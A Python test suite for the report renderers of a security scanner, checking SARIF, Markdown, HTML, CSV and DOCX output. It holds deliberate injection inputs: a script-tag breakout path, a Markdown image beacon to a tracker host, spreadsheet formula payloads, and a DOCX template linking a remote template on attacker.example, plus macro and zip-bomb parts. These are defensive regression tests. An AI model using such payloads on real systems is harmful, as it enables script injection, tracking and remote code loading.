import base64
import copy
import csv
import hashlib
import io
import json
import re
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

from crab_risk_scan import reports
from crab_risk_scan.reports import summary

ROOT = Path(__file__).resolve().parents[1]
FIXTURE = ROOT / "tests" / "fixtures" / "report-v3.json"
GENERATED_AT = "2026-11-20T12:30:00Z"


def load():
    return json.loads(FIXTURE.read_text(encoding="utf-8"))


def by_rule(report, rule):
    return next(f for f in report["findings"] if f["rule"] == rule)


def framework_report():
    report = load()
    report["imports"] = [i for i in report["imports"] if i["producer"] == "checkov"]
    report["imports"][0]["frameworks"] = [
        {"framework": "kubernetes", "status": "complete", "findings": 0},
        {"framework": "helm", "status": "skipped", "reason": "offline"},
    ]
    return report


EXECUTIVE_KEYS = {"variant", "meta", "metaRows", "policy", "posture", "metrics", "frameworkHeaders", "frameworks",
                  "recommendations", "findings", "top", "executiveTop", "labels"}
TECHNICAL_KEYS = {"variant", "meta", "metaRows", "policy", "posture", "frameworkHeaders", "frameworks",
                  "recommendations", "counts", "coverage", "coverage_complete", "comparison",
                  "exceptions", "errors", "inventory", "findings", "top", "priorityLimit", "labels", "profiles"}
TECHNICAL_FINDING_KEYS = {"severity", "severityRank", "riskRank", "category", "categoryLabel", "kind", "kindLabel",
                          "rule", "title", "location", "message", "details", "signals", "status", "suppressed",
                          "fingerprint", "help", "search"}


def crab_data(page):
    return json.loads(re.search(r'id="crab-data">(.*?)</script>', page, re.S).group(1))


def js_span(script, start):
    """The start and end offsets of the brace block that opens at or after ``start``."""
    begin = script.index("{", start)
    depth = 0
    for index in range(begin, len(script)):
        depth += {"{": 1, "}": -1}.get(script[index], 0)
        if depth == 0:
            return begin, index + 1
    raise AssertionError("unbalanced script")


ARRAY_MEMBERS = ("length", "slice", "forEach", "map", "filter")


def script_reads(variant):
    """Map each top-level ``data`` key the page script reads for ``variant`` to the nested keys it reads.

    The trace starts from every top-level statement of the script, that is the script without its named
    function bodies and without the variant branch not taken, and follows calls into named functions.
    """
    script = reports.html.SCRIPT
    functions, spans = {}, []
    for match in re.finditer(r"function (\w+)\(", script):
        begin, end = js_span(script, match.end())
        functions[match.group(1)] = script[begin:end]
        spans.append((match.start(), end))
    pieces, cursor = [], 0
    for begin, end in sorted(spans):
        if begin >= cursor:
            pieces.append(script[cursor:begin])
            cursor = end
    pieces.append(script[cursor:])
    top = "".join(pieces)
    branch_begin, branch_end = js_span(top, top.index('if (data.variant === "executive")'))
    other = re.match(r"\s*else\s*(?=\{)", top[branch_end:])
    assert other, "the variant branch has no else block"
    else_begin, else_end = js_span(top, branch_end + other.end())
    if variant == "executive":
        top = top[:else_begin] + top[else_end:]
    else:
        top = top[:branch_begin] + top[branch_end:]
    pending, bodies, seen = [top], [top], set()
    while pending:
        for name in re.findall(r"\b(\w+)\(", pending.pop()):
            if name in functions and name not in seen:
                seen.add(name)
                bodies.append(functions[name])
                pending.append(functions[name])
    reads = {}
    for body in bodies:
        for key, nested in re.findall(r"\bdata\.(\w+)(?:\.(\w+))?", body):
            reads.setdefault(key, set())
            if nested and nested not in ARRAY_MEMBERS:
                reads[key].add(nested)
        aliases = dict(re.findall(r"var (\w+) = data\.(\w+)(?:;|\[)", body))
        for key, alias in re.findall(r"data\.(\w+)\.forEach\(function \((\w+)\)", body):
            aliases[alias] = key
        for alias, key in aliases.items():
            for nested in re.findall(rf"\b{alias}\.(\w+)", body):
                if nested not in ARRAY_MEMBERS:
                    reads.setdefault(key, set()).add(nested)
    reads["labels"] |= set(re.findall(r"\bL\.(\w+)", "".join(bodies)))
    return reads


class RenderAllFormatsTests(unittest.TestCase):
    def test_every_format_renders_the_fixture_deterministically(self):
        report = load()
        for fmt in reports.FORMATS:
            templates = ("technical", "executive") if fmt in reports.TEMPLATE_FORMATS else (None,)
            for template in templates:
                with self.subTest(fmt=fmt, template=template):
                    first = reports.render(report, fmt, template=template, generated_at=GENERATED_AT)
                    second = reports.render(copy.deepcopy(report), fmt, template=template,
                                            generated_at=GENERATED_AT)
                    self.assertTrue(first)
                    self.assertEqual(first, second)
                    self.assertEqual(reports.render(report, fmt, template=template),
                                     reports.render(report, fmt, template=template))
                    if fmt in ("json", "sarif", "codequality", "vex"):
                        json.loads(first)

    def test_generated_at_appears_only_when_given(self):
        report = load()
        self.assertNotIn("2026-11-20T12:30", reports.render(report, "markdown").decode())
        self.assertIn("2026-11-20T12:30", reports.render(report, "markdown", generated_at=GENERATED_AT).decode())
        self.assertNotIn("timestamp", json.loads(reports.render(report, "vex"))["metadata"])
        self.assertEqual(json.loads(reports.render(report, "vex", generated_at=GENERATED_AT))["metadata"]
                         ["timestamp"], GENERATED_AT)

    def test_format_for_path_rules(self):
        cases = {
            "sbom.cdx.json": "sbom:cyclonedx-json", "sbom.spdx.json": "sbom:spdx-json",
            "out.vex.json": "vex", "out.codequality.json": "codequality",
            "gl-code-quality-report.json": "codequality", "report.sarif": "sarif",
            "report.sarif.json": "sarif", "REPORT.JSON": "json", "report.md": "markdown",
            "report.markdown": "markdown", "report.html": "html", "report.htm": "html",
            "report.csv": "csv", "report.docx": "docx",
        }
        for name, expected in cases.items():
            with self.subTest(name=name):
                self.assertEqual(reports.format_for_path(Path("out") / name), expected)
        with self.assertRaises(ValueError):
            reports.format_for_path("report.txt")
        self.assertEqual(reports.sbom_formats_for(["a.spdx.json", "b.cdx.json", "c.json", "d.cdx.json"]),
                         ["cyclonedx-json", "spdx-json"])

    def test_template_combinations(self):
        report = load()
        with self.assertRaises(ValueError):
            reports.render(report, "markdown", template="custom.docx")
        with self.assertRaises(ValueError):
            reports.render(report, "csv", template="executive")
        with self.assertRaises(ValueError):
            reports.render(report, "html", template="glossy")
        with self.assertRaises(ValueError):
            reports.render(report, "pdf")
        reports.render(report, "json", template="technical")

    def test_write_outputs_applies_templates_per_format(self):
        report = load()
        with tempfile.TemporaryDirectory() as folder:
            names = ["report.json", "report.md", "report.html", "report.csv", "gl-code-quality-report.json",
                     "report.vex.json", "report.sarif", "report.docx", "sbom.cdx.json"]
            paths = [Path(folder) / name for name in names]
            written = reports.write_outputs(report, paths, sboms={"cyclonedx-json": {"bomFormat": "CycloneDX"}},
                                            template="executive", generated_at=GENERATED_AT)
            self.assertEqual(written, paths)
            self.assertEqual(json.loads(paths[0].read_text(encoding="utf-8")), report)
            self.assertIn("# Security summary", paths[1].read_text(encoding="utf-8"))
            self.assertEqual(sorted(p.name for p in Path(folder).iterdir()), sorted(names))
            with self.assertRaises(ValueError):
                reports.write_outputs(report, [Path(folder) / "x.spdx.json"], sboms={})


class SarifTests(unittest.TestCase):
    def setUp(self):
        self.report = load()
        self.sarif = json.loads(reports.render(self.report, "sarif"))
        self.run = self.sarif["runs"][0]

    def test_rules_resolve_with_security_metadata(self):
        driver = self.run["tool"]["driver"]
        self.assertEqual(driver["version"], "0.3.0")
        self.assertEqual(driver["semanticVersion"], "0.3.0")
        rules = driver["rules"]
        self.assertEqual(len({rule["id"] for rule in rules}), len(rules))
        for result in self.run["results"]:
            rule = rules[result["ruleIndex"]]
            self.assertEqual(rule["id"], result["ruleId"])
        for rule in rules:
            self.assertIn("security", rule["properties"]["tags"])
            self.assertTrue(rule["helpUri"].startswith("https://"))
            self.assertTrue(rule["name"])
            self.assertTrue(rule["shortDescription"]["text"])
            score = float(rule["properties"]["security-severity"])
            self.assertTrue(0.0 < score <= 10.0)
        rule = next(r for r in rules if r["id"] == "trivy/CVE-2099-0001")
        self.assertEqual(rule["properties"]["security-severity"], "9.8")
        self.assertIn("sca", rule["properties"]["tags"])
        self.assertIn("external/cwe/cwe-79", rule["properties"]["tags"])
        self.assertIn("cwe-79", rule["properties"]["tags"])
        self.assertIn("cve-2099-0001", rule["properties"]["tags"])
        self.assertLessEqual(max(len(r["properties"]["tags"]) for r in rules), 10)
        self.assertEqual(rule["defaultConfiguration"]["level"], "error")
        self.assertEqual(next(r for r in rules if r["id"] == "osv/MAL-2026-1234")["helpUri"],
                         "https://osv.dev/vulnerability/MAL-2026-1234")

    def test_levels_regions_and_properties(self):
        expected = {"critical": "error", "high": "error", "medium": "warning", "unknown": "warning",
                    "low": "note", "info": "note"}
        for finding, result in zip(self.report["findings"], self.run["results"]):
            self.assertEqual(result["level"], expected[finding["severity"]])
            self.assertEqual(result["partialFingerprints"], {"crab/v2": finding["fingerprint"]})
            location = result["locations"][0]["physicalLocation"]
            self.assertGreaterEqual(location["region"]["startLine"], 1)
            self.assertEqual(result["properties"]["category"], finding["category"])
        secret = self.run["results"][0]
        self.assertEqual(secret["level"], "error")
        self.assertEqual(secret["locations"][0]["physicalLocation"]["region"],
                         {"startLine": 3, "endLine": 3, "startColumn": 12, "endColumn": 32})
        cve = self.run["results"][1]["properties"]
        self.assertEqual((cve["kev"], cve["epss"], cve["cvss"], cve["fixedVersion"], cve["new"], cve["riskType"]),
                         (True, 0.9731, 9.8, "1.0.1", True, "vulnerability"))
        self.assertEqual(cve["package"], "pkg:npm/widget@1.0.0")

    def test_code_flow_preserves_order_repeated_steps_and_encoded_paths(self):
        finding = by_rule(self.report, "G204")
        finding["data_flow"] = [
            {"path": "src/é #1%.go", "line": 31},
            {"path": "lib/value.go", "line": 9},
            {"path": "lib/value.go", "line": 9},
            {"path": finding["path"], "line": finding["line"]},
        ]
        results = json.loads(reports.render(self.report, "sarif"))["runs"][0]["results"]
        traced = next(result for result in results if result["ruleId"] == "gosec/G204")
        expected = [("src/%C3%A9%20%231%25.go", 31), ("lib/value.go", 9),
                    ("lib/value.go", 9), ("cmd/run.go", 27)]
        locations = [{"location": {"physicalLocation": {"artifactLocation": {"uri": uri},
                                                        "region": {"startLine": line}}}}
                     for uri, line in expected]
        self.assertEqual(traced.pop("codeFlows"), [{"threadFlows": [{"locations": locations}]}])
        self.assertTrue(all("codeFlows" not in result for result in self.run["results"]))
        self.assertEqual(results, self.run["results"])

    def test_image_findings_use_synthetic_locations(self):
        result = next(r for r in self.run["results"] if r["ruleId"] == "trivy/CVE-2099-0002")
        location = result["locations"][0]
        self.assertEqual(location["physicalLocation"]["artifactLocation"]["uri"],
                         "crab-image/sha256-" + "a" * 64 + "/debian/openssl/3.0.11-1")
        self.assertTrue(result["properties"]["syntheticLocation"])
        self.assertIn("pkg:deb/debian/openssl", location["logicalLocations"][0]["fullyQualifiedName"])
        license_result = next(r for r in self.run["results"] if r["ruleId"] == "crab/CRAB-LIC-001")
        self.assertEqual(license_result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
                         "crab-inventory/npm/agpl-lib/2.0.0")

    def test_suppressions_provenance_and_invocations(self):
        suppressed = [r for r in self.run["results"] if "suppressions" in r]
        self.assertEqual(len(suppressed), 2)
        statuses = {r["ruleId"]: r["suppressions"][0] for r in suppressed}
        not_affected = statuses["crab/CRAB-CTR-001"]
        self.assertEqual(not_affected["kind"], "external")
        self.assertEqual(not_affected["properties"]["exceptionStatus"], "not_affected")
        self.assertEqual(not_affected["justification"], "The orchestrator enforces runAsNonRoot.")
        self.assertEqual(statuses["shellcheck/SC2086"]["properties"]["exceptionStatus"], "accepted")
        self.assertEqual(self.run["versionControlProvenance"],
                         [{"repositoryUri": "https://github.com/example/demo-service", "revisionId": "4f1c2e9",
                           "branch": "main"}])
        self.assertEqual(self.run["automationDetails"]["id"], "crab-risk-scan/")
        self.assertTrue(self.run["invocations"][0]["executionSuccessful"])

        report = load()
        report["revision"] = None
        report["errors"] = [{"reason": "invalid_report", "producer": "bandit", "input": 1}]
        run = json.loads(reports.render(report, "sarif"))["runs"][0]
        self.assertNotIn("versionControlProvenance", run)
        invocation = run["invocations"][0]
        self.assertFalse(invocation["executionSuccessful"])
        self.assertEqual(invocation["toolExecutionNotifications"][0]["level"], "error")
        self.assertIn("invalid_report", invocation["toolExecutionNotifications"][0]["message"]["text"])


class MarkdownTests(unittest.TestCase):
    def test_untrusted_strings_are_escaped(self):
        report = load()
        finding = by_rule(report, "G204")
        finding["path"] = "cmd/a|b`c`<img src=x>\nnext.go"
        text = reports.render(report, "markdown").decode("utf-8")
        self.assertIn("cmd/a\\|b\\`c\\`&lt;img src=x&gt; next.go", text)
        self.assertNotIn("a|b", text)
        self.assertNotIn("`c`", text)
        self.assertNotIn("<img", text)
        row = next(line for line in text.splitlines() if "cmd/a" in line and line.startswith("| High | [gosec"))
        unescaped = re.findall(r"(?<!\\)\|", row)
        self.assertEqual(len(unescaped), 10)

    def test_help_links_cannot_inject_markdown(self):
        # Regression (security review F3): help_uri comes from imported reports and was placed in
        # Markdown links unencoded, allowing image beacons and table-cell spoofing.
        report = load()
        finding = by_rule(report, "G204")
        finding["help_uri"] = 'https://a.example/x)![t](https://tracker.example/p.png|cell"title\'`'
        text = reports.render(report, "markdown").decode("utf-8")
        self.assertNotIn("![t]", text)
        self.assertNotIn("](https://tracker.example", text)
        row = next(line for line in text.splitlines() if line.startswith("| High | [gosec"))
        self.assertEqual(len(re.findall(r"(?<!\\)\|", row)), 10)
        self.assertIn("https://a.example/x%29!%5Bt%5D%28https://tracker.example/p.png%7Ccell%22title%27%60", row)
        rules = json.loads(reports.render(report, "sarif"))["runs"][0]["tool"]["driver"]["rules"]
        markdown = next(r for r in rules if r["id"] == "gosec/G204")["help"]["markdown"]
        self.assertEqual(markdown.count("]("), 1)
        self.assertNotIn("![", markdown)
        self.assertNotIn("|", markdown)

    def test_framework_coverage_distinguishes_zero_from_skipped(self):
        report = framework_report()
        report["imports"][0]["frameworks"][1]["reason"] = "off|line\n<unsafe>"
        for variant in ("technical", "executive"):
            with self.subTest(variant=variant):
                text = reports.render(report, "markdown", template=variant).decode()
                self.assertIn("| 6 | checkov | kubernetes | complete | 0 |  |", text)
                self.assertIn(r"| 6 | checkov | helm | skipped |  | off\|line &lt;unsafe&gt; |", text)
                self.assertIn("Coverage is incomplete", text)

    def test_empty_framework_evidence_does_not_claim_complete_coverage(self):
        report = framework_report()
        report["imports"][0].update(origin="report", status="imported", frameworks=[])
        text = reports.render(report, "markdown").decode()
        self.assertIn("Coverage is incomplete", text)
        self.assertNotIn("Coverage is complete.", text)

    def test_sections_and_executive_variant(self):
        report = load()
        text = reports.render(report, "markdown").decode("utf-8")
        for heading in ("## Summary", "## Coverage", "## Comparison", "## Prioritized findings",
                        "## Findings by category", "## Exceptions", "## Expired and stale exceptions",
                        "## Errors", "## Inventory and licenses", "> [!CAUTION]"):
            self.assertIn(heading, text)
        executive = reports.render(report, "markdown", template="executive").decode("utf-8")
        for heading in ("## Posture", "## Key metrics", "## Top risks", "## Recommendations"):
            self.assertIn(heading, executive)
        self.assertNotIn("## Findings by category", executive)


class HtmlTests(unittest.TestCase):
    def test_script_path_is_escaped_and_csp_hash_matches(self):
        report = load()
        hostile = "src/</script><script>alert(1)</script>.py"
        by_rule(report, "B323")["path"] = hostile
        page = reports.render(report, "html").decode("utf-8")
        self.assertNotIn("<script>alert", page)
        self.assertNotIn("</script><script>", page)
        self.assertNotIn("innerHTML", page)
        data = re.search(r'<script type="application/json" id="crab-data">(.*?)</script>', page, re.S).group(1)
        self.assertIn("\\u003c/script\\u003e", data)
        self.assertIn(hostile, json.loads(data)["findings"][7]["location"])
        scripts = re.findall(r"<script>(.*?)</script>", page, re.S | re.IGNORECASE)
        self.assertEqual(len(scripts), 1)
        digest = base64.b64encode(hashlib.sha256(scripts[0].encode("utf-8")).digest()).decode()
        csp = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)">', page).group(1)
        self.assertIn(f"script-src 'sha256-{digest}'", csp)
        self.assertIn("default-src 'none'", csp)
        style = re.search(r"<style>(.*?)</style>", page, re.S).group(1)
        style_digest = base64.b64encode(hashlib.sha256(style.encode("utf-8")).digest()).decode()
        self.assertIn(f"style-src 'sha256-{style_digest}'", csp)
        self.assertIn("@media print", style)
        self.assertIn("prefers-color-scheme:dark", style)

    def test_framework_table_data_preserves_unknown_count(self):
        page = reports.render(framework_report(), "html").decode()
        data = json.loads(re.search(r'id="crab-data">(.*?)</script>', page, re.S).group(1))
        self.assertEqual(data["frameworks"], [[6, "checkov", "kubernetes", "complete", 0, None],
                                              [6, "checkov", "helm", "skipped", None, "offline"]])
        self.assertFalse(data["coverage_complete"])

    def test_executive_variant(self):
        page = reports.render(load(), "html", template="executive").decode("utf-8")
        data = crab_data(page)
        self.assertEqual(data["variant"], "executive")
        self.assertEqual(data["posture"]["rating"], "critical")
        self.assertEqual(set(data), EXECUTIVE_KEYS)
        self.assertTrue(data["findings"])
        for finding in data["findings"]:
            self.assertEqual(set(finding), {"severity", "title", "categoryLabel", "signals"})
        self.assertEqual(set(data["policy"]),
                         {"status", "headline", "minimum_severity", "actionable", "suppressed", "violations"})
        self.assertEqual(set(data["meta"]), {"target", "tool", "tool_version"})

    def test_executive_payload_covers_what_the_script_reads(self):
        reads = script_reads("executive")
        data = crab_data(reports.render(load(), "html", template="executive").decode("utf-8"))
        self.assertTrue({"findings", "top", "policy", "metrics", "labels"} <= set(reads))
        self.assertEqual(set(reads), set(data))
        for key, nested in reads.items():
            with self.subTest(key=key):
                if key == "findings":
                    for finding in data["findings"]:
                        self.assertEqual(set(finding), nested)
                elif isinstance(data[key], dict):
                    self.assertEqual(set(data[key]), nested)
                elif isinstance(data[key], list) and nested:
                    for item in data[key]:
                        self.assertEqual(set(item), nested)

    def test_technical_payload_covers_what_the_script_reads(self):
        reads = script_reads("technical")
        data = crab_data(reports.render(load(), "html").decode("utf-8"))
        self.assertEqual(data["variant"], "technical")
        self.assertEqual(set(data), TECHNICAL_KEYS)
        self.assertEqual(data["priorityLimit"], reports.html.PRIORITY_LIMIT)
        self.assertIsNotNone(data["inventory"])
        self.assertTrue({"findings", "top", "priorityLimit", "counts", "coverage", "comparison", "exceptions",
                         "errors", "inventory", "labels"} <= set(reads))
        self.assertEqual(set(reads), set(data))
        for key, nested in reads.items():
            with self.subTest(key=key):
                value = data[key]
                items = value if isinstance(value, list) else [value]
                for item in items:
                    if isinstance(item, dict):
                        self.assertLessEqual(nested, set(item))

    def test_technical_finding_views_exceptions_and_order(self):
        # script_reads() does not follow callback or helper parameters, so pin these fields directly.
        report = load()
        data = crab_data(reports.render(report, "html").decode("utf-8"))
        self.assertEqual(len(data["findings"]), len(report["findings"]))
        for view in data["findings"]:
            self.assertEqual(set(view), TECHNICAL_FINDING_KEYS)
        index = {finding["fingerprint"]: position for position, finding in enumerate(report["findings"])}
        expected = [index[finding["fingerprint"]] for finding in summary.top_risks(report)]
        self.assertNotEqual(expected, sorted(expected))
        self.assertEqual(data["top"], expected)
        self.assertEqual([data["findings"][i]["riskRank"] for i in data["top"]], list(range(len(expected))))
        self.assertTrue(data["exceptions"])
        for row in data["exceptions"]:
            label = summary.EXCEPTION_LABELS.get(row["status"], row["status"])
            self.assertEqual(row["statusLabel"], label + ("" if row["suppressed"] else " (not applied)"))

    def test_executive_html_embeds_no_finding_locations(self):
        report = load()
        for index, finding in enumerate(report["findings"]):
            finding["path"] = f"synthetic-secret-path-{index}.env"
            finding["fingerprint"] = f"synthfp{index:02d}" + "e" * 56
            finding["message"] = f"synthetic-guidance-{index}"
        report["errors"] = [{"reason": "synthetic-error", "producer": "crab", "path": "synthetic-error-path.txt"}]
        report["comparison"]["fixed"][0].update(path="synthetic-fixed-path.py", fingerprint="synthfixed" + "f" * 54)
        report["policy"]["stale_exceptions"] = ["synthstale" + "a" * 54]
        report["policy"]["expired_exceptions"] = [{"fingerprint": "synthexpired" + "b" * 52, "expires": "2026-01-01"}]
        self.assertTrue(any(f.get("suppressed") for f in report["findings"]))
        executive = reports.render(report, "html", template="executive").decode("utf-8")
        technical = reports.render(report, "html").decode("utf-8")
        markers = ["synthetic-secret-path", "synthfp", "synthetic-guidance", "synthetic-error",
                   "synthfixed", "synthetic-fixed-path", "synthstale", "synthexpired"]
        for marker in markers:
            with self.subTest(marker=marker):
                self.assertNotIn(marker, executive)
                self.assertIn(marker, technical)
        for index, finding in enumerate(report["findings"]):
            self.assertIn(f"synthetic-secret-path-{index}.env", technical)
            self.assertIn(finding["fingerprint"], technical)

    def test_executive_top_risks_are_limited_and_ordered(self):
        report = load()
        template = by_rule(report, "B323")
        for index in range(reports.html.EXECUTIVE_TOP):
            extra = copy.deepcopy(template)
            extra.update(rule=f"SYN{index:03d}", severity="high", fingerprint=f"{index:064x}",
                         path=f"src/synthetic_{index}.py")
            report["findings"].append(extra)
        data = crab_data(reports.render(report, "html", template="executive").decode("utf-8"))
        self.assertEqual(len(data["findings"]), reports.html.EXECUTIVE_TOP)
        self.assertEqual(data["top"], list(range(reports.html.EXECUTIVE_TOP)))
        expected = [summary.title(f) for f in summary.top_risks(report)[:reports.html.EXECUTIVE_TOP]]
        self.assertEqual([f["title"] for f in data["findings"]], expected)
        self.assertIn("gosec/G204", expected)
        markdown = reports.render(report, "markdown", template="executive").decode("utf-8")
        section = markdown[markdown.index("## Top risks"):]
        positions = [section.index(title) for title in expected]
        self.assertEqual(positions, sorted(positions))

    def test_executive_size_does_not_grow_with_findings(self):
        report = load()
        bigger = copy.deepcopy(report)
        template = by_rule(bigger, "SC2086")
        for index in range(500):
            extra = copy.deepcopy(template)
            extra.update(rule=f"SYN{index:03d}", severity="low", suppressed=False, exception=None,
                         fingerprint=f"{index + 1:064x}", path=f"scripts/synthetic_{index}.sh")
            bigger["findings"].append(extra)
        small_exec = reports.render(report, "html", template="executive", generated_at=GENERATED_AT)
        big_exec = reports.render(bigger, "html", template="executive", generated_at=GENERATED_AT)
        self.assertLess(abs(len(big_exec) - len(small_exec)), 200)
        small_tech = reports.render(report, "html", generated_at=GENERATED_AT)
        big_tech = reports.render(bigger, "html", generated_at=GENERATED_AT)
        self.assertGreater(len(big_tech), len(small_tech) + 500 * 100)


class CsvTests(unittest.TestCase):
    def test_formula_injection_guard(self):
        report = load()
        finding = by_rule(report, "G204")
        finding["rule"] = "=HYPERLINK(\"http://x\")"
        finding["path"] = "+cmd.go"
        by_rule(report, "CVE-2099-0001")["package"]["name"] = "@SUM(A1)"
        rows = list(csv.DictReader(io.StringIO(reports.render(report, "csv").decode("utf-8"))))
        self.assertEqual(len(rows), len(report["findings"]))
        self.assertEqual(list(rows[0]), list(reports.csv_report.COLUMNS))
        hostile = next(r for r in rows if r["fingerprint"] == finding["fingerprint"])
        self.assertEqual(hostile["rule"], "'=HYPERLINK(\"http://x\")")
        self.assertEqual(hostile["path"], "'+cmd.go")
        self.assertEqual(hostile["title"], "gosec/=HYPERLINK(\"http://x\")")
        for value in ("-2+3", "\tcmd", "\rcmd"):
            self.assertEqual(reports.csv_report.guard(value), "'" + value)
        self.assertEqual(reports.csv_report.guard(-1.5), -1.5)
        package_row = next(r for r in rows if r["rule"] == "CVE-2099-0001")
        self.assertEqual(package_row["package"], "'@SUM(A1)")
        self.assertEqual((package_row["cvss"], package_row["kev"], package_row["new"]), ("9.8", "true", "true"))
        suppressed = next(r for r in rows if r["rule"] == "SC2086")
        self.assertEqual((suppressed["status"], suppressed["exception_status"]), ("suppressed", "accepted"))


class DocxTests(unittest.TestCase):
    def setUp(self):
        import docx
        self.docx = docx

    def text_of(self, document):
        parts = [p.text for p in document.paragraphs]
        for table in document.tables:
            for row in table.rows:
                parts.extend(cell.text for cell in row.cells)
        return "\n".join(parts)

    def test_docx_replaces_only_xml_forbidden_characters(self):
        report = load()
        valid = "Ω\ud7ff\ue000\ufffd\U00010000\U0010ffff"
        forbidden = "\x00\x08\x0b\x0c\x0e\x1f\ud800\udfff\ufffe\uffff"
        report["target"] = valid + forbidden + "\t\nend"
        document = self.docx.Document(io.BytesIO(reports.render(report, "docx")))
        self.assertEqual(document.core_properties.subject, valid + " " * len(forbidden) + "\t\nend")

    def test_builtin_templates_open(self):
        report = load()
        for template, heading in (("technical", "Detailed findings"), ("executive", "Key metrics")):
            with self.subTest(template=template):
                data = reports.render(report, "docx", template=template, generated_at=GENERATED_AT)
                document = self.docx.Document(io.BytesIO(data))
                text = self.text_of(document)
                self.assertIn(heading, text)
                self.assertIn("demo-service", text)
                self.assertEqual(document.core_properties.created.isoformat()[:19], "2026-11-20T12:30:00")
                self.assertEqual(document.core_properties.modified.isoformat()[:19], "2026-11-20T12:30:00")
                with zipfile.ZipFile(io.BytesIO(data)) as archive:
                    self.assertEqual({info.date_time for info in archive.infolist()}, {(2026, 11, 20, 12, 30, 0)})
        technical = self.text_of(self.docx.Document(io.BytesIO(reports.render(report, "docx"))))
        for section in ("Executive summary", "Scope and coverage", "Policy", "Findings by severity",
                        "Exceptions", "Appendix: methodology"):
            self.assertIn(section, technical)

    def test_framework_coverage_table(self):
        for variant in ("technical", "executive"):
            with self.subTest(variant=variant):
                data = reports.render(framework_report(), "docx", template=variant)
                document = self.docx.Document(io.BytesIO(data))
                rows = [[cell.text for cell in row.cells] for table in document.tables for row in table.rows]
                self.assertIn(["6", "checkov", "kubernetes", "complete", "0", ""], rows)
                self.assertIn(["6", "checkov", "helm", "skipped", "", "offline"], rows)

    def make_template(self, folder, marker=True):
        document = self.docx.Document()
        document.add_paragraph("Report for {{TARGET}} at {{REVISION}}")
        split = document.add_paragraph()
        split.add_run("Branch {{BRA")
        split.add_run("NCH}} on {{DATE}}")
        document.add_paragraph("Before")
        if marker:
            document.add_paragraph("{{CRAB_REPORT}}")
        document.add_paragraph("After")
        table = document.add_table(rows=1, cols=1)
        table.rows[0].cells[0].text = "Tool {{TOOL_VERSION}}"
        section = document.sections[0]
        section.header.paragraphs[0].text = "Header {{TARGET}}"
        section.footer.paragraphs[0].text = "Footer {{TOOL_VERSION}}"
        path = Path(folder) / "brand.docx"
        document.save(path)
        return path

    def test_custom_template_placeholders_and_marker(self):
        report = load()
        by_rule(report, "G204")["path"] = "{{TARGET}}.go"
        with tempfile.TemporaryDirectory() as folder:
            path = self.make_template(folder)
            data = reports.render(report, "docx", template=str(path), generated_at=GENERATED_AT)
            self.assertEqual(data, reports.render(report, "docx", template=path, generated_at=GENERATED_AT))
            document = self.docx.Document(io.BytesIO(data))
            paragraphs = [p.text for p in document.paragraphs]
            self.assertEqual(paragraphs[0], "Report for demo-service at 4f1c2e9")
            self.assertEqual(paragraphs[1], "Branch main on 2026-11-20")
            self.assertNotIn("{{CRAB_REPORT}}", paragraphs)
            self.assertLess(paragraphs.index("Before"), paragraphs.index("Executive summary"))
            self.assertLess(paragraphs.index("Executive summary"), paragraphs.index("After"))
            self.assertIn("Tool 0.3.0", self.text_of(document))
            self.assertIn("{{TARGET}}.go", self.text_of(document))
            section = document.sections[0]
            self.assertEqual(section.header.paragraphs[0].text, "Header demo-service")
            self.assertEqual(section.footer.paragraphs[0].text, "Footer 0.3.0")

            path = self.make_template(folder, marker=False)
            document = self.docx.Document(io.BytesIO(reports.render(report, "docx", template=path)))
            paragraphs = [p.text for p in document.paragraphs]
            self.assertLess(paragraphs.index("After"), paragraphs.index("Executive summary"))

    def test_invalid_template_and_missing_extra(self):
        report = load()
        with tempfile.TemporaryDirectory() as folder:
            bogus = Path(folder) / "bogus.docx"
            bogus.write_bytes(b"not a zip")
            with self.assertRaises(ValueError):
                reports.render(report, "docx", template=bogus)
            with self.assertRaises(ValueError):
                reports.render(report, "docx", template=Path(folder) / "missing.docx")
        with mock.patch.dict(sys.modules, {"docx": None}):
            with self.assertRaisesRegex(ValueError, r"crab-risk-scan\[docx\]"):
                reports.render(report, "docx")

    def rewrite(self, source, target, *, add=None, replace=None):
        """Copy a DOCX, optionally adding parts or rewriting one part's bytes."""
        with zipfile.ZipFile(source) as archive, zipfile.ZipFile(target, "w", zipfile.ZIP_DEFLATED) as out:
            for info in archive.infolist():
                data = archive.read(info)
                if replace and info.filename == replace[0]:
                    data = replace[1](data)
                out.writestr(info.filename, data)
            for name, data in (add or {}).items():
                out.writestr(name, data)
        return target

    def test_template_safety_checks(self):
        # Regression (security review F6): custom templates were loaded without an expansion limit
        # and external parts (remote templates, images, UNC targets) were copied into reports.
        report = load()
        with tempfile.TemporaryDirectory() as folder:
            base = self.make_template(folder)
            rels = "word/_rels/document.xml.rels"
            external = (b'<Relationship Id="rIdX" TargetMode="External" Target="\\\\attacker.example\\t.dotm" '
                        b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"/>')
            hyperlink = (b'<Relationship Id="rIdY" Target="https://example.com/" TargetMode="External" '
                         b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink"/>')
            remote = self.rewrite(base, Path(folder) / "remote.docx",
                                  replace=(rels, lambda data: data.replace(b"</Relationships>",
                                                                           external + b"</Relationships>")))
            with self.assertRaisesRegex(ValueError, "external content"):
                reports.render(report, "docx", template=remote)
            for name, data in (("utf16", external), ("malformed", b"<Relationship")):
                def encode(part):
                    xml = part.decode("utf-8").split("?>", 1)[-1]
                    return xml.replace("</Relationships>", data.decode() + "</Relationships>").encode("utf-16")
                invalid = self.rewrite(base, Path(folder) / f"{name}.docx", replace=(rels, encode))
                with self.subTest(name=name), self.assertRaises(ValueError):
                    reports.render(report, "docx", template=invalid)
            linked = self.rewrite(base, Path(folder) / "linked.docx",
                                  replace=(rels, lambda data: data.replace(b"</Relationships>",
                                                                           hyperlink + b"</Relationships>")))
            self.docx.Document(io.BytesIO(reports.render(report, "docx", template=linked)))
            macro = self.rewrite(base, Path(folder) / "macro.docx", add={"word/vbaProject.bin": b"\0" * 16})
            with self.assertRaisesRegex(ValueError, "macros"):
                reports.render(report, "docx", template=macro)
            bomb = self.rewrite(base, Path(folder) / "bomb.docx", add={"word/media/filler.bin": b"\0" * (3 << 20)})
            with mock.patch("crab_risk_scan.reports.docx_report.TEMPLATE_EXPANDED_LIMIT", 2 << 20):
                with self.assertRaisesRegex(ValueError, "expands beyond"):
                    reports.render(report, "docx", template=bomb)


